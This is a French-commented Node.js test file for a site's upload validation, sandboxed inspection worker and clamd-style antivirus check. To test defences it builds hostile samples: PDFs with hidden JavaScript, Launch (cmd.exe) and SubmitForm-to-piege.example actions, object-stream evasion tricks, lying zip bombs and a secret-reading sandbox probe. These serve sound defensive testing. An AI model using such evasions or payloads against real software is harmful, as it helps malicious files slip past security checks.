// Fichiers envoyés : lus en entier dans un processus séparé, aux droits et à la mémoire limités, puis analysés par l'antivirus
// du serveur s'il est réglé. L'antivirus est ici un faux service qui parle le même langage que clamd (commande INSTREAM).
const { test, before, after } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const net = require('node:net');
const os = require('node:os');
const path = require('node:path');
const zlib = require('node:zlib');
const { createHash } = require('node:crypto');

const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'fichiers-test-'));
Object.assign(process.env, { DATA_DIR: tmp, MAIL_TRANSPORT: 'memory', SECRET_DU_TEST: 'ne-pas-transmettre' });
const { db } = require('../src/database/connection');
const { antivirus: settings } = require('../src/config');
const users = require('../src/services/user.service');
const members = require('../src/services/member.service');
const documents = require('../src/services/document.service');
const upkeep = require('../src/services/upkeep.service');
const { inspect, limits } = require('../src/services/inspect.service');
const { PDF_CSP } = require('../src/middlewares/security');
const ExcelJS = require('exceljs');
const JSZip = require('jszip');
const PDFDocument = require('pdfkit');
const sharp = require('sharp');

const pdf = (draw, options) => new Promise((resolve) => {
  const doc = new PDFDocument(options);
  const parts = [];
  doc.on('data', (d) => parts.push(d));
  doc.on('end', () => resolve(Buffer.concat(parts)));
  draw(doc);
  doc.end();
});
const picture = (width = 60, height = 40) => sharp({ create: { width, height, channels: 3, background: '#009460' } });
const half = (buffer) => buffer.subarray(0, buffer.length >> 1);
const refused = (text) => (err) => err.status === 400 && text.test(err.message);

let base;
let server;
let member;
let admin;
before(async () => {
  const passwordHash = users.hashPassword('tortue-verte-1');
  const account = (email, role) => users.create({ full_name: `Compte ${role}`, email, university: 'U', city: 'C', passwordHash, mustChangePassword: false, role });
  account('membre@fichiers.test', 'member');
  account('bureau@fichiers.test', 'admin');
  server = require('../src/app').createApp().listen(0);
  await new Promise((r) => server.once('listening', r));
  base = `http://127.0.0.1:${server.address().port}`;
  const signIn = async (email) => {
    const res = await fetch(`${base}/api/auth/login`, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ email, password: 'tortue-verte-1' }) });
    const cookie = res.headers.get('set-cookie').split(';')[0];
    return (method, url, body, headers = {}) => fetch(base + url, { method, body, headers: { cookie, ...headers } });
  };
  member = await signIn('membre@fichiers.test');
  admin = await signIn('bureau@fichiers.test');
});
after(() => server.close());

const send = async (content, name = 'document') => {
  const form = new FormData();
  form.append('proof', new Blob([content]), name);
  const res = await member('POST', '/api/auth/proof', form);
  return { status: res.status, body: await res.json() };
};
const memberRow = () => users.findByEmail('membre@fichiers.test');
const uploads = () => fs.readdirSync(documents.UPLOAD_DIR);

test('documents : PDF et images lus en entier ; abîmés, protégés ou porteurs d’un programme, ils sont refusés', async () => {
  const good = await pdf((d) => d.text('Lettre d’admission').addPage().text('Page 2'));
  const [png, jpg] = [await picture().png().toBuffer(), await picture().jpeg().toBuffer()];
  assert.ok((await documents.check(good)).buffer.equals(good), 'un PDF accepté est gardé tel quel');
  for (const image of [png, jpg]) assert.equal((await sharp((await documents.check(image)).buffer).metadata()).width, 60);

  const broken = refused(/illisible ou abîmé/);
  for (const [name, content] of Object.entries({
    'PDF coupé': half(good), 'PNG coupé': half(png), 'JPG coupé': half(jpg), 'PDF réduit à ses premiers octets': Buffer.from(`%PDF-1.4\n${' '.repeat(200)}`),
    'PNG réduit à ses premiers octets': Buffer.from([0x89, 0x50, 0x4e, 0x47, 1, 2, 3, 4]),
  })) await assert.rejects(documents.check(content), broken, name);
  await assert.rejects(documents.check(await pdf((d) => d.text('x'), { userPassword: 'secret' })), refused(/mot de passe/));
  await assert.rejects(documents.check(await pdf((d) => d.file(Buffer.from('MZ'), { name: 'programme.exe' }))), refused(/fichier joint/));
  await assert.rejects(documents.check(await pdf((d) => { d._root.data.OpenAction = { Type: 'Action', S: 'JavaScript', JS: new String('app.alert(1)') }; })), refused(/programme/));
  await assert.rejects(documents.check(await picture(9000, 9000).png().toBuffer()), refused(/trop lourd/));
});

/** Chiffrement d'un PDF « impression interdite » qui s'ouvre sans mot de passe (norme PDF, le plus ancien : RC4, 40 bits). */
const md5 = (...parts) => createHash('md5').update(Buffer.concat(parts)).digest();
function rc4(key, data) {
  const s = Array.from({ length: 256 }, (_, i) => i);
  for (let i = 0, j = 0; i < 256; i++) { j = (j + s[i] + key[i % key.length]) & 255; [s[i], s[j]] = [s[j], s[i]]; }
  let [i, j] = [0, 0];
  return Buffer.from(data).map((byte) => { i = (i + 1) & 255; j = (j + s[i]) & 255; [s[i], s[j]] = [s[j], s[i]]; return byte ^ s[(s[i] + s[j]) & 255]; });
}
const PAD = Buffer.from('28bf4e5e4e758a4164004e56fffa01082e2e00b6d0683e802f0ca9fe6453697a', 'hex');
const OWNER = Buffer.alloc(32, 7);
const FILE_KEY = md5(PAD, OWNER, Buffer.from([0xfc, 0xff, 0xff, 0xff]), Buffer.alloc(16, 1)).subarray(0, 5);
const ENCRYPT = `/Encrypt<</Filter/Standard/V 1/R 2/P -4/O<${OWNER.toString('hex')}>/U<${rc4(FILE_KEY, PAD).toString('hex')}>>>/ID[<${'01'.repeat(16)}><${'01'.repeat(16)}>]`;

/** PDF écrit objet par objet, en clair, ou rangés dans un bloc compressé (et chiffré), comme le font la plupart des logiciels. */
function rawPdf(objects, packed = false, encrypted = false) {
  let file = '%PDF-1.5\n';
  const at = [];
  const add = (content) => { at.push(file.length); file += `${at.length + (packed ? objects.length : 0)} 0 obj${content}endobj\n`; };
  if (!packed) {
    objects.forEach(add);
    const start = file.length;
    file += `xref\n0 ${at.length + 1}\n0000000000 65535 f \n${at.map((o) => `${String(o).padStart(10, '0')} 00000 n \n`).join('')}trailer<</Size ${at.length + 1}/Root 1 0 R>>\nstartxref\n${start}\n%%EOF`;
    return Buffer.from(file, 'latin1');
  }
  const n = objects.length;
  let offset = 0;
  const index = objects.map((o, i) => { const line = `${i + 1} ${offset} `; offset += o.length + 1; return line; }).join('');
  const clear = zlib.deflateSync(Buffer.from(`${index}${objects.join(' ')}`, 'latin1'));
  const block = (encrypted ? rc4(md5(FILE_KEY, Buffer.from([n + 1, 0, 0, 0, 0])).subarray(0, 10), clear) : clear).toString('latin1');
  add(`<</Type/ObjStm/N ${n}/First ${index.length}/Filter/FlateDecode/Length ${block.length}>>stream\n${block}\nendstream `);
  const entry = (type, a, b) => Buffer.from([type, a >> 24, a >> 16, a >> 8, a, b]).toString('latin1');
  const start = file.length;
  const table = entry(0, 0, 0) + objects.map((o, i) => entry(2, n + 1, i)).join('') + entry(1, at[0], 0) + entry(1, start, 0);
  add(`<</Type/XRef/Size ${n + 3}/W[1 4 1]/Root 1 0 R${encrypted ? ENCRYPT : ''}/Length ${table.length}>>stream\n${table}\nendstream `);
  return Buffer.from(`${file}startxref\n${start}\n%%EOF`, 'latin1');
}

/** Modifie un PDF déjà écrit, puis corrige la position de son sommaire technique. */
function rebuild(file, from, to) {
  const changed = file.replace(from, () => to);
  assert.notEqual(changed, file);
  const shift = changed.length - file.length;
  const start = Number(file.match(/startxref\n(\d+)/)[1]) + shift;
  return Buffer.from(changed.replace(/startxref\n\d+/, `startxref\n${start}`), 'latin1');
}

test('PDF : aucune action cachée ne passe, où qu’elle soit ; un document ordinaire passe', async () => {
  const js = '<</S/JavaScript/JS(app.alert(1))>>';
  const make = (catalog = '', page = '', ...others) => (packed, encrypted) => rawPdf([`<</Type/Catalog/Pages 2 0 R${catalog}>>`, '<</Type/Pages/Kids[3 0 R]/Count 1>>',
    `<</Type/Page/Parent 2 0 R/MediaBox[0 0 200 200]${page}>>`, ...others], packed, encrypted);
  const link = (action) => make('', `/Annots[<</Type/Annot/Subtype/Link/Rect[0 0 99 99]/A${action}>>]`);
  const trapped = {
    'à l’ouverture': make(`/OpenAction${js}`), 'nom déguisé': make('/OpenAction<</S/J#61vaScript/JS(app.alert(1))>>'), 'sur une page': make('', `/AA<</O${js}>>`),
    'derrière un lien': link(js), 'nom déguisé derrière un lien': link('<</S/J#61vaScript/JS(app.alert(1))>>'),
    'enchaînée à une autre': make(`/OpenAction<</S/GoTo/D[3 0 R/Fit]/Next${js}>>`),
    'dans le sommaire': make('/Outlines 4 0 R', '', '<</Type/Outlines/First 5 0 R/Last 5 0 R/Count 1>>', `<</Title(a)/Parent 4 0 R/A${js}>>`),
    'programme lancé': make('/OpenAction<</S/Launch/F(cmd.exe)>>'), 'programme derrière un lien': link('<</S/Launch/F(cmd.exe)>>'),
    'données envoyées': make('/OpenAction<</S/SubmitForm/F(https://piege.example)>>'), 'formulaire XFA': make('/AcroForm<</XFA[(form)(<xdp></xdp>)]/Fields[]>>'),
  };
  for (const [name, build] of Object.entries(trapped)) {
    for (const packed of [false, true]) await assert.rejects(documents.check(build(packed)), refused(/programme/), `${name}${packed ? ', bloc compressé' : ''}`);
  }
  // Fichiers fabriqués pour cacher le bloc compressé à ce contrôle : le lecteur de PDF les ouvre quand même
  const packed = make('', '/Annots[<</Type/Annot/Subtype/Link/Rect[0 0 99 99]/A<</S 4 0 R/JS(app.alert(1))>>>>]', '/JavaScript')(true).toString('latin1');
  for (const [name, from, to] of [
    ['en-tête très long', '/Filter', `/X(${' '.repeat(5000)})/Filter`], ['faux début d’objet', '/Filter', '/X(1 0 obj)/Filter'],
    ['type absent', '/Type/ObjStm', ''], ['faux bloc précédent', '/Filter', '/X(stream\n)/Filter'], ['faux bloc juste avant', '>>stream\n', '/X(stream\n)>>stream\n'], ['fin de ligne inhabituelle', '>>stream\n', '>>stream \r'],
  ]) await assert.rejects(documents.check(rebuild(packed, from, to)), refused(/programme/), name);
  // Bloc compressé d'une façon que ce contrôle ne sait pas lire : refusé aussi
  const hex = Buffer.from(make()(true).toString('latin1').replace(/(\/Filter)\/FlateDecode\/Length \d+>>stream\n([^]*?)\nendstream/, (_, filter, block) => {
    const text = `${Buffer.from(block, 'latin1').toString('hex')}>`;
    return `${filter}[/ASCIIHexDecode/FlateDecode]/Length ${text.length}>>stream\n${text}\nendstream`;
  }), 'latin1');
  await assert.rejects(documents.check(hex), (err) => err.status === 400);

  const lesson = zlib.deflateSync('BT (Cours : HTML/CSS/JavaScript) Tj ET').toString('latin1');
  const [photoJpg, photoPng] = await Promise.all([picture(900, 700).jpeg().toBuffer(), picture(900, 1200).png().toBuffer()]);
  for (const [name, content] of Object.entries({
    'objets en clair': make()(false), 'objets compressés': make()(true), 'objets compressés et chiffrés': make()(true, true),
    'texte de page qui parle de JavaScript': make('', '/Contents 4 0 R', `<</Filter/FlateDecode/Length ${lesson.length}>>stream\n${lesson}\nendstream `)(false),
    'lien vers un site': link('<</S/URI/URI(https://pku.edu.cn)>>')(true),
    'texte non compressé d’un vrai bloc de page': await pdf((d) => d.text('Admission'), { compress: false }),
    'photos et sommaire': await pdf((d) => { d.outline.addItem('Badge'); d.image(photoJpg, 0, 0); d.image(photoPng, 0, 99); d.outline.addItem('Suite'); }),
    'texte qui parle de JavaScript': await pdf((d) => d.text('Cours : HTML/CSS/JavaScript, /Launch, /SubmitForm')),
    'impression interdite par l’université, sans mot de passe à l’ouverture': await pdf((d) => d.text('Admission'), { ownerPassword: 'secret', permissions: { printing: false } }),
  })) assert.ok((await documents.check(content)).buffer.equals(content), name);
});

test('contrôle des fichiers : vérifié au démarrage du serveur', async () => {
  assert.equal(await require('../src/services/inspect.service').selfTest(), true);
});

test('images : réécrites sans les données cachées (position GPS, texte ajouté après l’image)', async () => {
  const photo = await picture().withExif({ IFD0: { Copyright: 'DONNEE-CACHEE' } }).jpeg().toBuffer();
  const trapped = Buffer.concat([photo, Buffer.from('<script>piege()</script>')]);
  assert.ok(trapped.includes('DONNEE-CACHEE') && trapped.includes('piege'));
  const { buffer } = await documents.check(trapped);
  assert.ok(!buffer.includes('DONNEE-CACHEE') && !buffer.includes('piege'));
});

/** Modèle Excel du bureau, modifié par `change(zip, feuille)`. */
async function workbook(change) {
  const zip = await JSZip.loadAsync(await members.buildTemplate('fr'));
  const sheet = 'xl/worksheets/sheet1.xml';
  await change(zip, sheet, await zip.file(sheet).async('string'));
  return zip.generateAsync({ type: 'nodebuffer', compression: 'DEFLATE' });
}

test('Excel : taille réellement décompressée plafonnée, même si le fichier ment ; mémoire, durée et longueur limitées', async () => {
  const heavy = (size) => workbook((zip) => zip.file('xl/media/zeros.bin', Buffer.alloc(size)));
  // 30 Mo une fois décompressé : un fichier permis (15 Mo) garde de la place pour son texte, qui se compresse beaucoup
  assert.equal((await inspect('excel', await heavy(29 * 1024 * 1024)))[0].name, 'Membres');
  await assert.rejects(inspect('excel', await heavy(30 * 1024 * 1024)), refused(/décompressé/));
  const bomb = await heavy(60e6);
  assert.ok(bomb.length < 200e3);
  await assert.rejects(inspect('excel', bomb), refused(/décompressé/));
  // Même bombe, qui annonce 1 000 octets au lieu de 60 millions
  const liar = Buffer.from(bomb);
  let at = -1;
  do at = liar.indexOf('PK\x01\x02', at + 1, 'latin1'); while (liar.toString('latin1', at + 46, at + 64) !== 'xl/media/zeros.bin');
  liar.writeUInt32LE(1000, at + 24);
  await assert.rejects(inspect('excel', liar), refused(/décompressé/));
  // Parties cachées à ce contrôle : nombre annoncé trop petit, commentaire, octets ajoutés
  const fewer = Buffer.from(bomb);
  fewer.writeUInt16LE(fewer.readUInt16LE(fewer.length - 12) - 1, fewer.length - 12);
  for (const odd of [fewer, Buffer.concat([bomb, Buffer.from('x')]), Buffer.concat([Buffer.from('PK'), bomb]), half(bomb)]) {
    await assert.rejects(inspect('excel', odd), refused(/illisible/));
  }
  // Autre document dans une archive zip (OpenOffice, Word) : le message dit quoi faire
  const other = new JSZip().file('content.xml', '<x/>').generateAsync({ type: 'nodebuffer' });
  await assert.rejects(members.importWorkbook(await other), refused(/pas un fichier Excel/));
  // Petit fichier qui demande 17 milliards de cellules fusionnées : seul le processus de contrôle s'arrête
  const merged = await workbook((zip, sheet, xml) => zip.file(sheet, xml.replace('</sheetData>', '</sheetData><mergeCells count="1"><mergeCell ref="A1:XFD1048576"/></mergeCells>')));
  await assert.rejects(inspect('excel', merged), refused(/volumineux/));
  const rows = async (n) => {
    const wb = new ExcelJS.Workbook();
    const sheet = wb.addWorksheet('Membres');
    for (let i = 0; i <= n; i++) sheet.addRow([`Nom ${i}`]);
    return Buffer.from(await wb.xlsx.writeBuffer());
  };
  assert.equal((await inspect('excel', await rows(300)))[0].rows.length, 301);
  await assert.rejects(inspect('excel', await rows(5001)), refused(/5000 lignes/));

  const { timeoutMs } = limits;
  limits.timeoutMs = 1;
  try { await assert.rejects(inspect('excel', await rows(1)), refused(/volumineux/)); } finally { limits.timeoutMs = timeoutMs; }
  assert.equal((await fetch(`${base}/api/organisation`)).status, 200); // le site répond toujours
});

test('processus de contrôle : ni secret, ni base, ni écriture, ni autre programme', async () => {
  // Même lancement que le vrai, avec un autre contenu : ce qu'un fichier piégé obtiendrait en prenant la main
  const { childOptions } = require('../src/services/inspect.service');
  const { fork } = require('node:child_process');
  const probe = path.join(__dirname, '..', 'src', 'workers', 'inspect.js');
  const code = `const fs = require('node:fs'); const out = {}; const tries = { env: () => process.env.SECRET_DU_TEST, base: () => fs.readFileSync(${JSON.stringify(path.join(tmp, 'vote.db'))}).length,
    code: () => fs.readFileSync(${JSON.stringify(path.join(__dirname, '..', 'package-lock.json'))}).length, ecrire: () => { fs.writeFileSync(${JSON.stringify(path.join(tmp, 'x'))}, 'x'); return 1; },
    programme: () => require('node:child_process').execSync('echo 1').length }; for (const [k, f] of Object.entries(tries)) { try { out[k] = f() ?? null; } catch (e) { out[k] = e.code; } } process.send(out);`;
  const options = childOptions();
  const child = fork(probe, [], { ...options, execArgv: [...options.execArgv, '--eval', code] });
  const found = await new Promise((resolve) => { child.on('message', resolve); child.on('close', () => resolve(null)); });
  child.kill();
  assert.deepEqual(found, { env: null, base: 'ERR_ACCESS_DENIED', code: 'ERR_ACCESS_DENIED', ecrire: 'ERR_ACCESS_DENIED', programme: 'ERR_ACCESS_DENIED' });
});

test('antivirus : document infecté refusé à l’envoi, bloqué avant ouverture ; antivirus muet : rien ne passe', async () => {
  const good = await pdf((d) => d.text('Lettre d’admission'));
  assert.equal((await send(good)).status, 200);
  const id = memberRow().id;
  const open = (headers) => admin('GET', `/api/admin/users/${id}/proof`, undefined, headers);
  assert.equal((await (await admin('GET', '/api/admin/users')).json()).antivirus, false);

  // Faux clamd : relit exactement le fichier reçu, et répond selon `verdict`
  let verdict = 'OK';
  let received = null;
  const clamd = net.createServer((socket) => {
    let data = Buffer.alloc(0);
    socket.on('data', (d) => {
      data = Buffer.concat([data, d]);
      let at = 'zINSTREAM\0'.length;
      const parts = [];
      while (at + 4 <= data.length) {
        const size = data.readUInt32BE(at);
        if (size === 0) { received = Buffer.concat(parts); return socket.end(verdict && `stream: ${verdict}\0`); }
        if (at + 4 + size > data.length) return;
        parts.push(data.subarray(at + 4, at + 4 + size));
        at += 4 + size;
      }
    });
  }).listen(0, '127.0.0.1');
  await new Promise((r) => clamd.once('listening', r));
  settings.address = `127.0.0.1:${clamd.address().port}`;
  try {
    const big = await pdf((d) => d.text('x').image(Buffer.from(picturePng), 0, 0));
    assert.equal((await send(big)).status, 200);
    assert.ok(received.equals(big), 'le fichier entier est analysé');
    const opened = await open();
    assert.equal(opened.status, 200);
    assert.ok(Buffer.from(await opened.arrayBuffer()).equals(big));
    assert.equal(opened.headers.get('content-security-policy'), PDF_CSP);

    verdict = 'Eicar-Test-Signature FOUND'; // menace apprise depuis l'envoi
    const before = uploads();
    const refusedUpload = await send(good);
    assert.equal(refusedUpload.status, 422);
    assert.match(refusedUpload.body.error, /antivirus/);
    assert.deepEqual(uploads(), before);
    const blocked = await open({ Accept: 'text/html' });
    assert.equal(blocked.status, 422);
    assert.match(blocked.headers.get('content-type'), /text\/plain/); // message lisible dans l'onglet
    assert.match(await blocked.text(), /bloqué/);
    assert.deepEqual({ ...db.prepare('SELECT action, actor_name FROM audit_log ORDER BY id DESC').get() }, { action: 'member.proof_blocked', actor_name: 'Compte admin' });

    for (const silent of ['', 'INSTREAM size limit exceeded. ERROR']) {
      verdict = silent;
      assert.equal((await send(good)).status, 503);
      assert.equal((await open()).status, 503);
    }
  } finally { await new Promise((r) => clamd.close(r)); }
  const views = () => db.prepare("SELECT COUNT(*) AS n FROM audit_log WHERE action = 'member.proof_view'").get().n;
  const before = views();
  assert.equal((await open()).status, 503); // service arrêté
  // Le bureau est prévenu, et l'alerte disparaît seule quand l'antivirus répond de nouveau
  const alerts = async () => (await (await admin('GET', '/api/admin/approvals')).json()).alerts.join();
  assert.match(await alerts(), /antivirus/);
  verdict = 'OK';
  await new Promise((r) => clamd.listen(Number(settings.address.split(':')[1]), '127.0.0.1', r));
  await upkeep.run();
  for (let i = 0; i < 50 && await alerts(); i++) await new Promise((r) => setTimeout(r, 20));
  assert.equal(await alerts(), '');
  await new Promise((r) => clamd.close(r));
  assert.equal(views(), before); // rien n'a été montré : aucune consultation au journal
  settings.address = 'antivirus.exemple.org:3310'; // une autre machine : jamais
  assert.notEqual((await open()).status, 200);
  settings.address = '';
});

test('document ouvert par le bureau : page sans script, et sans les réglages qui empêchent Safari de l’afficher', async () => {
  for (const rule of ["default-src 'none'", "object-src 'self'", "connect-src 'self'", "style-src 'unsafe-inline'", "frame-ancestors 'none'"]) assert.ok(PDF_CSP.includes(rule), rule);
  assert.doesNotMatch(PDF_CSP, /sandbox|script-src/); // « sandbox » : page vide dans les versions de Safari d'avant 2025
  assert.equal((await send(picturePng)).status, 200);
  const opened = await admin('GET', `/api/admin/users/${memberRow().id}/proof`);
  assert.equal(opened.headers.get('content-type'), 'image/png');
  assert.equal(opened.headers.get('x-content-type-options'), 'nosniff');
  assert.match(opened.headers.get('content-security-policy'), /^default-src 'none'.*sandbox$/);
});

test('document impossible à enregistrer : la demande du bureau reste, et aucun fichier ne traîne', async () => {
  users.setProofRequest(memberRow().id, 'Photo illisible');
  const before = { files: uploads(), row: memberRow() };
  db.exec("CREATE TRIGGER panne BEFORE UPDATE OF proof_file ON users BEGIN SELECT RAISE(ABORT, 'panne'); END");
  const { error } = console;
  console.error = () => {};
  try { assert.equal((await send(await pdf((d) => d.text('Lettre')))).status, 500); } finally { console.error = error; db.exec('DROP TRIGGER panne'); }
  assert.deepEqual({ files: uploads(), row: memberRow() }, before);
});
let picturePng;
before(async () => { picturePng = await sharp(require('node:crypto').randomBytes(300 * 300 * 3), { raw: { width: 300, height: 300, channels: 3 } }).png().toBuffer(); });

test('envois répétés par un même membre : un à la fois, et limités', async () => {
  const { security } = require('../src/config');
  const good = await pdf((d) => d.text('Lettre'));
  const statuses = (await Promise.all([send(good), send(good), send(good)])).map((r) => r.status).sort();
  assert.deepEqual(statuses, [200, 429, 429]); // il ne remplit pas la file de contrôle des autres
  assert.equal((await send(good)).status, 200);
  assert.equal(uploads().length, 1); // chaque envoi remplace le précédent
  let last;
  for (let i = 0; i <= security.uploadsPerMember; i++) last = await send(Buffer.from('pas un document'));
  assert.equal(last.status, 429);
});
